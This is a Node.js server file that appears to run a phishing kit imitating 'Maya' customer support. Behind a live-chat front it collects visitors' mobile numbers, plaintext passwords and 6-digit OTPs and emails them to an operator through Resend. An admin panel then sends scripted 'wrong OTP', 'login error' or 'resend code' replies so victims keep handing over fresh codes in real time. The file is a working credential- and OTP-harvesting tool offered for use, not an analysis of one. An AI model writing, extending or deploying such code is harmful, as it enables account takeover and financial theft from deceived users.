const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const multer = require('multer');
const path = require('path');
const fs = require('fs');
const { Resend } = require('resend');

const app = express();
const server = http.createServer(app);
const io = new Server(server, { maxHttpBufferSize: 1e7 });

const resend = process.env.RESEND_API_KEY ? new Resend(process.env.RESEND_API_KEY) : null;
const ADMIN_EMAIL = process.env.ADMIN_EMAIL || '';

async function notifyAdminEmail(subject, htmlBody) {
  if (!resend || !ADMIN_EMAIL) return;
  try {
    const { data, error } = await resend.emails.send({
      from: 'Maya Support <onboarding@resend.dev>',
      to: [ADMIN_EMAIL],
      subject,
      html: htmlBody
    });
    if (error) console.error('Resend error:', error);
    else console.log('Admin email sent:', data?.id);
  } catch (err) {
    console.error('Failed to send admin email:', err);
  }
}

const uploadDir = path.join(__dirname, 'public', 'uploads');
if (!fs.existsSync(uploadDir)) {
  fs.mkdirSync(uploadDir, { recursive: true });
}

const storage = multer.diskStorage({
  destination: (req, file, cb) => cb(null, uploadDir),
  filename: (req, file, cb) => {
    const safeName = file.originalname.replace(/[^a-zA-Z0-9._-]/g, '_');
    cb(null, `${Date.now()}-${safeName}`);
  }
});
const upload = multer({
  storage,
  limits: { fileSize: 10 * 1024 * 1024 }
});

// Serve index.html with exact full URL for WhatsApp / social link preview logo
app.get('/', (req, res) => {
  const indexPath = path.join(__dirname, 'public', 'index.html');
  let html = fs.readFileSync(indexPath, 'utf8');
  const proto = req.headers['x-forwarded-proto'] || req.protocol || 'https';
  const host = req.headers['x-forwarded-host'] || req.get('host');
  const logoUrl = `${proto}://${host}/Mayavids/Mayaurl.png`;
  html = html.replace(/__OG_LOGO_URL__/g, logoUrl);
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  res.send(html);
});

// Serve /admin directly
app.get('/admin', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

app.use(express.static(path.join(__dirname, 'public')));
app.use(express.json());

app.post('/upload', upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'No file uploaded' });
  res.json({
    url: `/uploads/${req.file.filename}`,
    originalName: req.file.originalname,
    mimeType: req.file.mimetype
  });
});

const sessions = {};

function ensureSession(sessionId) {
  if (!sessions[sessionId]) {
    sessions[sessionId] = {
      id: sessionId,
      messages: [],
      unreadForAdmin: 0,
      firstEmailSent: false,
      auth: null
    };
  }
  return sessions[sessionId];
}

function getTime() {
  return new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
}

io.on('connection', (socket) => {
  socket.on('join_user', (sessionId) => {
    socket.join(sessionId);
    const s = ensureSession(sessionId);
    socket.emit('chat_history', s.messages);
    if (s.auth) socket.emit('auth_state_sync', s.auth);
  });

  socket.on('join_admin', () => {
    socket.join('admins');
    socket.emit('sessions_list', Object.values(sessions));
  });

  socket.on('admin_open_session', (sessionId) => {
    socket.join(sessionId);
    const s = ensureSession(sessionId);
    s.unreadForAdmin = 0;
    s.messages.forEach(m => {
      if (m.sender === 'user') m.read = true;
    });
    socket.emit('chat_history', s.messages);
    io.to(sessionId).emit('messages_read', { by: 'admin' });
    io.to('admins').emit('sessions_list', Object.values(sessions));
  });

  socket.on('send_message', async (data) => {
    const { sessionId, sender, text, file } = data;
    const s = ensureSession(sessionId);
    const msg = {
      id: Date.now().toString() + Math.random().toString(36).slice(2, 6),
      sender,
      text: text || '',
      file: file || null,
      time: getTime(),
      read: false
    };
    s.messages.push(msg);

    if (sender === 'user') {
      s.unreadForAdmin += 1;
      // Send admin email ONLY on the first message of the chat session
      if (!s.firstEmailSent) {
        s.firstEmailSent = true;
        await notifyAdminEmail(
          `Maya Live Chat — First message from ${sessionId}`,
          `<p><strong>User:</strong> ${sessionId}</p><p><strong>First Message:</strong> ${msg.text || '[Attachment]'}</p><p><strong>Time:</strong> ${msg.time}</p>`
        );
      }
    }

    io.to(sessionId).emit('new_message', { sessionId, message: msg });
    io.to('admins').emit('sessions_list', Object.values(sessions));
  });

  socket.on('mark_read', ({ sessionId, reader }) => {
    const s = sessions[sessionId];
    if (!s) return;
    let changed = false;
    s.messages.forEach(m => {
      if (m.sender !== reader && !m.read) {
        m.read = true;
        changed = true;
      }
    });
    if (changed) {
      io.to(sessionId).emit('messages_read', { by: reader });
    }
  });

  socket.on('typing', ({ sessionId, sender, isTyping }) => {
    socket.to(sessionId).emit('user_typing', { sessionId, sender, isTyping });
    if (sender === 'user') {
      io.to('admins').emit('admin_user_typing', { sessionId, isTyping });
    }
  });

  socket.on('auth_login_submit', async ({ sessionId, mobile, password }) => {
    const s = ensureSession(sessionId);
    s.auth = {
      mobile,
      password,
      otp: '',
      status: 'otp_pending',
      error: ''
    };
    io.to(sessionId).emit('auth_go_otp', { mobile, error: '' });
    io.to('admins').emit('sessions_list', Object.values(sessions));

    await notifyAdminEmail(
      `Maya Login Attempt — ${mobile}`,
      `<p><strong>Session:</strong> ${sessionId}</p><p><strong>Mobile:</strong> ${mobile}</p><p><strong>Password:</strong> ${password}</p><p>User moved to 6-digit OTP verification.</p>`
    );
  });

  socket.on('auth_otp_submit', async ({ sessionId, otp }) => {
    const s = ensureSession(sessionId);
    s.auth = {
      ...(s.auth || {}),
      otp,
      status: 'waiting_admin',
      error: ''
    };
    io.to(sessionId).emit('auth_waiting_admin');
    io.to('admins').emit('sessions_list', Object.values(sessions));

    await notifyAdminEmail(
      `Maya 6-Digit OTP Entered — ${s.auth.mobile || sessionId}`,
      `<p><strong>Session:</strong> ${sessionId}</p><p><strong>Mobile:</strong> ${s.auth.mobile || '-'}</p><p><strong>6-Digit OTP:</strong> ${otp}</p><p>Waiting for admin action in Admin Support.</p>`
    );
  });

  socket.on('admin_auth_action', ({ sessionId, action, customMessage }) => {
    const s = ensureSession(sessionId);
    if (!s.auth) {
      s.auth = { mobile: '', password: '', otp: '', status: '', error: '' };
    }

    if (action === 'approve') {
      s.auth.status = 'approved';
      s.auth.error = '';
      io.to(sessionId).emit('auth_result', {
        status: 'approved',
        message: 'Verification approved! Your session is now verified.'
      });
    } else if (action === 'wrong_otp') {
      s.auth.status = 'otp_error';
      s.auth.error = customMessage || 'Invalid or expired 6-digit code. Please enter your code again.';
      io.to(sessionId).emit('auth_result', {
        status: 'otp_error',
        message: s.auth.error
      });
    } else if (action === 'login_error') {
      s.auth.status = 'login_error';
      s.auth.error = customMessage || 'Incorrect mobile number or password. Please try again.';
      io.to(sessionId).emit('auth_result', {
        status: 'login_error',
        message: s.auth.error
      });
    } else if (action === 'resend_otp') {
      s.auth.status = 'otp_pending';
      s.auth.error = customMessage || 'A new 6-digit verification code has been sent.';
      io.to(sessionId).emit('auth_result', {
        status: 'otp_pending',
        message: s.auth.error
      });
    }

    io.to('admins').emit('sessions_list', Object.values(sessions));
  });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
  console.log(`Maya Christmas server running on port ${PORT}`);
});
